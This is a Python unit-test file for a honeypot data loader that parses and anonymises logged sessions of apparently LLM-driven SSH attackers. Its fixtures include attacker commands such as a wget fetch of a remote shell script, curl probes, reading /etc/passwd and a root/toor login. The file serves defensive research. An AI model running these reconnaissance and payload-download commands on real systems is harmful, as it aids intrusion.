"""Unit tests for Honey for the Agent / LLM-honeypot loader (SP1a - Member B)."""

from __future__ import annotations

import gzip
import json
import tempfile
import unittest
from pathlib import Path

import pandas as pd

from src.common.taxonomy import BehaviorClass
from src.m1_data_pipeline.anonymizer import hash_ip
from src.m1_data_pipeline.honey_agent_loader import (
    load_honey_agent_sessions,
    render_data_card_markdown,
    summarize_dataset_for_card,
)
from src.m1_data_pipeline.schema import SESSION_COLUMNS

SALT = "unit-test-honey-salt"


class TestHoneyAgentLoader(unittest.TestCase):
    def test_cowrie_format_llm_logs_schema_anonymization_and_corrupted_lines(self) -> None:
        events = [
            {
                "eventid": "cowrie.session.connect",
                "timestamp": "2026-11-01T10:00:00Z",
                "session": "llm_sess_01",
                "src_ip": "198.51.100.42",
                "protocol": "ssh",
            },
            {
                "eventid": "cowrie.login.success",
                "timestamp": "2026-11-01T10:00:01Z",
                "session": "llm_sess_01",
                "src_ip": "198.51.100.42",
                "username": "root",
                "password": "toor",
            },
            {
                "eventid": "cowrie.command.input",
                "timestamp": "2026-11-01T10:00:02.500Z",
                "session": "llm_sess_01",
                "input": "uname -a; curl http://203.0.113.9/check",
            },
            {
                "eventid": "cowrie.command.input",
                "timestamp": "2026-11-01T10:00:04.000Z",
                "session": "llm_sess_01",
                "input": "ssh admin@10.0.0.8 -p 22",
            },
            {
                "eventid": "cowrie.session.closed",
                "timestamp": "2026-11-01T10:00:06.000Z",
                "session": "llm_sess_01",
                "duration": 6.0,
            },
        ]

        with tempfile.TemporaryDirectory() as tmp:
            tmp_dir = Path(tmp)
            raw_file = tmp_dir / "llm_cowrie.jsonl"
            lines = [json.dumps(e) for e in events]
            lines.insert(2, "{corrupted json line without closing brace")
            lines.append("not-a-json-object")
            raw_file.write_text("\n".join(lines) + "\n", encoding="utf-8")

            out_pq = tmp_dir / "honey_agent.parquet"
            df = load_honey_agent_sessions(raw_file, out_pq, salt=SALT)

            self.assertEqual(tuple(df.columns), SESSION_COLUMNS)
            self.assertEqual(len(df), 1)
            self.assertEqual(df.attrs["corrupted_lines"], 2)
            self.assertIn("cowrie", df.attrs["detected_formats"])

            row = df.iloc[0]
            self.assertEqual(int(row["label_id"]), int(BehaviorClass.LLM_AGENT))
            self.assertEqual(row["src_ip_hash"], hash_ip("198.51.100.42", salt=SALT))
            self.assertAlmostEqual(row["first_cmd_delay_sec"], 1.5, places=3)
            self.assertEqual(list(row["command_iats"]), [1.5])
            self.assertEqual(row["command_count"], 2)

            # No raw source IP or command URL/IP leaks
            serialized = df.to_json(date_format="iso")
            self.assertNotIn("198.51.100.42", serialized)
            self.assertNotIn("203.0.113.9", " ".join(row["commands"]))
            self.assertNotIn("10.0.0.8", " ".join(row["commands"]))
            self.assertIn("<URL>", row["commands"][0])
            self.assertIn("<IP>", row["commands"][1])

            # Parquet roundtrip preserves exact schema & dtypes
            reloaded = pd.read_parquet(out_pq)
            self.assertEqual(tuple(reloaded.columns), SESSION_COLUMNS)
            self.assertEqual(int(reloaded.iloc[0]["label_id"]), int(BehaviorClass.LLM_AGENT))
            self.assertTrue(pd.api.types.is_datetime64_any_dtype(reloaded["start_time"]))

    def test_session_record_format_and_non_llm_metadata_guard(self) -> None:
        records = [
            {
                "session_id": "trace_llm_1",
                "src_ip": "192.0.2.10",
                "start_time": "2026-11-02T08:00:00Z",
                "is_llm": True,
                "llm_model": "gpt-4o",
                "turns": [
                    {
                        "role": "agent",
                        "command": "ip addr",
                        "timestamp": "2026-11-02T08:00:01Z",
                        "exit_code": 127,
                    },
                    {
                        "role": "honeypot",
                        "content": "bash: ip: command not found",
                        "timestamp": "2026-11-02T08:00:01.100Z",
                    },
                    {
                        "role": "agent",
                        "command": "ifconfig; wget http://198.51.100.99/x.sh",
                        "timestamp": "2026-11-02T08:00:02.600Z",
                        "exit_code": 0,
                    },
                ],
                "download_urls": ["http://198.51.100.99/x.sh"],
            },
            {
                # Explicitly non-LLM human session in a mixed archive must NOT get label_id = 5
                "session_id": "trace_human_1",
                "src_ip": "192.0.2.20",
                "start_time": "2026-11-02T09:00:00Z",
                "is_llm": False,
                "actor_type": "human",
                "commands": ["ls -la", "cd /etc", "cat /etc/passwd"],
                "command_iats": [2.1, 4.3],
            },
            {
                # Explicitly non-LLM unknown actor -> label_id must remain null (not forced to 5)
                "session_id": "trace_other_1",
                "src_ip": "192.0.2.30",
                "is_llm": False,
                "commands": ["uname -a"],
            },
        ]

        with tempfile.TemporaryDirectory() as tmp:
            gz_path = Path(tmp) / "traces.jsonl.gz"
            with gzip.open(gz_path, "wt", encoding="utf-8") as fh:
                for rec in records:
                    fh.write(json.dumps(rec) + "\n")
                fh.write("{broken_json\n")

            df = load_honey_agent_sessions(gz_path, salt=SALT)
            self.assertEqual(tuple(df.columns), SESSION_COLUMNS)
            self.assertEqual(len(df), 3)
            self.assertEqual(df.attrs["corrupted_lines"], 1)

            by_id = df.set_index("raw_session_id")
            self.assertEqual(int(by_id.loc["trace_llm_1", "label_id"]), int(BehaviorClass.LLM_AGENT))
            self.assertEqual(by_id.loc["trace_llm_1", "command_count"], 2)
            self.assertEqual(by_id.loc["trace_llm_1", "failed_command_count"], 1)
            self.assertAlmostEqual(by_id.loc["trace_llm_1", "first_cmd_delay_sec"], 1.0, places=3)
            self.assertEqual(list(by_id.loc["trace_llm_1", "command_iats"]), [1.6])
            self.assertIn("<URL>", by_id.loc["trace_llm_1", "commands"][1])
            self.assertEqual(
                list(by_id.loc["trace_llm_1", "download_urls"]),
                ["http://198.51.100.99/x.sh"],
            )

            # Non-LLM guards
            self.assertEqual(
                int(by_id.loc["trace_human_1", "label_id"]),
                int(BehaviorClass.HUMAN_INTERACTIVE),
            )
            self.assertTrue(pd.isna(by_id.loc["trace_other_1", "label_id"]))

            # Raw source IPs must never leak
            serialized = df.to_json(date_format="iso")
            for ip in ("192.0.2.10", "192.0.2.20", "192.0.2.30"):
                self.assertNotIn(ip, serialized)

    def test_require_explicit_llm_meta_leaves_unverified_records_null(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            p = Path(tmp) / "unverified.jsonl"
            p.write_text(
                json.dumps({"session_id": "s1", "src_ip": "10.1.1.1", "commands": ["id"]}) + "\n",
                encoding="utf-8",
            )
            df = load_honey_agent_sessions(p, assume_verified_llm=False, salt=SALT)
            self.assertEqual(len(df), 1)
            self.assertTrue(pd.isna(df.iloc[0]["label_id"]))

    def test_data_card_summary_and_markdown_render(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            tmp_dir = Path(tmp)
            p = tmp_dir / "llm.json"
            p.write_text(
                json.dumps(
                    [
                        {
                            "session_id": "a1",
                            "src_ip": "203.0.113.1",
                            "start_time": "2026-11-01T00:00:00Z",
                            "commands": ["uname -a", "id"],
                            "command_iats": [1.2],
                        }
                    ]
                ),
                encoding="utf-8",
            )
            pq = tmp_dir / "honey_agent.parquet"
            df = load_honey_agent_sessions(p, pq, salt=SALT)
            summary = summarize_dataset_for_card(df, input_paths=p, output_parquet_path=pq)
            md = render_data_card_markdown(summary, output_parquet_path=str(pq))

            self.assertEqual(summary["n_sessions"], 1)
            self.assertEqual(summary["llm_verified_sessions"], 1)
            self.assertIn("llm_agent", md)
            self.assertIn("Data Card: Honey for the Agent", md)

    def test_zenodo_nested_turn_format_timing_errors_and_ignored_metadata(self) -> None:
        turn_session = [
            [
                ["You are a Linux shell operator.", "2026-05-23T23:00:00.370479"],
                ["Welcome to Ubuntu\r\nroot@ubuntu:~# ", 50.0],
            ],
            [
                ["uname -a; curl http://203.0.113.5/probe", 1550.0],
                ["Linux ubuntu 6.8.0\nroot@ubuntu:~# ", 2050.0],
                ["raw_command", "uname -a"],
            ],
            [
                ["sudo badcmd 10.0.0.7", 3550.0],
                ["sudo: badcmd: command not found\nroot@ubuntu:~# ", 4100.0],
            ],
            [
                ["", 4600.0],
                ["root@ubuntu:~# ", 4700.0],
            ],
            [
                ["cat /etc/nonexistent", 5550.0],
                ["cat: /etc/nonexistent: No such file or directory\nroot@ubuntu:~# ", 6000.0],
                ["raw_command", "cat /etc/nonexistent"],
            ],
        ]

        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            # Top-level ignored files: inputs.json, .DS_Store, __MACOSX/
            (root / "inputs.json").write_text(json.dumps(["prompt 1", "prompt 2"]), encoding="utf-8")
            (root / ".DS_Store").write_text("binary-junk", encoding="utf-8")
            mac_dir = root / "__MACOSX" / "Logs_final" / "prompt_1" / "20" / "plain_cowrie" / "qwen3_4b"
            mac_dir.mkdir(parents=True)
            (mac_dir / "._session01.json").write_text("junk", encoding="utf-8")
            (mac_dir / "session01.json").write_text("junk", encoding="utf-8")

            # Two real Zenodo session files in different model/backend folders
            s1_dir = root / "Logs_final" / "prompt_1" / "20" / "plain_cowrie" / "qwen3_4b"
            s2_dir = root / "Logs_final" / "prompt_2" / "30" / "real_ssh" / "llama3.1_8b"
            s1_dir.mkdir(parents=True)
            s2_dir.mkdir(parents=True)
            (s1_dir / "session01.json").write_text(json.dumps(turn_session), encoding="utf-8")
            (s2_dir / "session01.json").write_text(json.dumps([turn_session[0]]), encoding="utf-8")

            out_pq = root / "honey_agent.parquet"
            df = load_honey_agent_sessions(root, out_pq, salt=SALT)

            self.assertEqual(tuple(df.columns), SESSION_COLUMNS)
            self.assertEqual(len(df), 2)
            self.assertEqual(df.attrs["corrupted_lines"], 0)
            self.assertEqual(df.attrs["detected_formats"], ["zenodo_turns"])
            self.assertEqual(df["session_id"].nunique(), 2)
            self.assertEqual(df["src_ip_hash"].nunique(), 2)

            by_raw = df.set_index("raw_session_id")
            r1 = by_raw.loc["prompt_1/20/plain_cowrie/qwen3_4b/session01"]
            self.assertEqual(int(r1["label_id"]), int(BehaviorClass.LLM_AGENT))
            self.assertEqual(r1["command_count"], 3)  # empty "" command skipped
            self.assertEqual(r1["failed_command_count"], 2)  # command not found + No such file
            self.assertAlmostEqual(r1["first_cmd_delay_sec"], 1.5, places=3)  # (1550 - 50) / 1000
            self.assertEqual(list(r1["command_iats"]), [2.0, 2.0])  # 1550->3550->5550 ms
            self.assertAlmostEqual(r1["duration_sec"], 6.0, places=3)  # max elapsed 6000 ms
            self.assertIn("<URL>", r1["commands"][0])
            self.assertIn("<IP>", r1["commands"][1])
            self.assertNotIn("203.0.113.5", " ".join(r1["commands"]))
            self.assertNotIn("10.0.0.7", " ".join(r1["commands"]))
            self.assertEqual(
                r1["src_ip_hash"],
                hash_ip("zenodo_llm:prompt_1:plain_cowrie:qwen3_4b", salt=SALT),
            )

            # Turn-0-only session (0 commands) handled cleanly
            r2 = by_raw.loc["prompt_2/30/real_ssh/llama3.1_8b/session01"]
            self.assertEqual(int(r2["label_id"]), int(BehaviorClass.LLM_AGENT))
            self.assertEqual(r2["command_count"], 0)
            self.assertTrue(pd.isna(r2["first_cmd_delay_sec"]))
            self.assertAlmostEqual(r2["duration_sec"], 0.05, places=3)

            summary = summarize_dataset_for_card(df, input_paths=root, output_parquet_path=out_pq)
            self.assertEqual(summary["zenodo_prompts"], ["prompt_1", "prompt_2"])
            self.assertEqual(summary["zenodo_backends"], ["plain_cowrie", "real_ssh"])
            self.assertEqual(summary["zenodo_models"], ["llama3.1_8b", "qwen3_4b"])
            md = render_data_card_markdown(summary, output_parquet_path=str(out_pq))
            self.assertIn("10.5281/zenodo.20818246", md)
            self.assertIn("qwen3_4b", md)


if __name__ == "__main__":
    unittest.main()
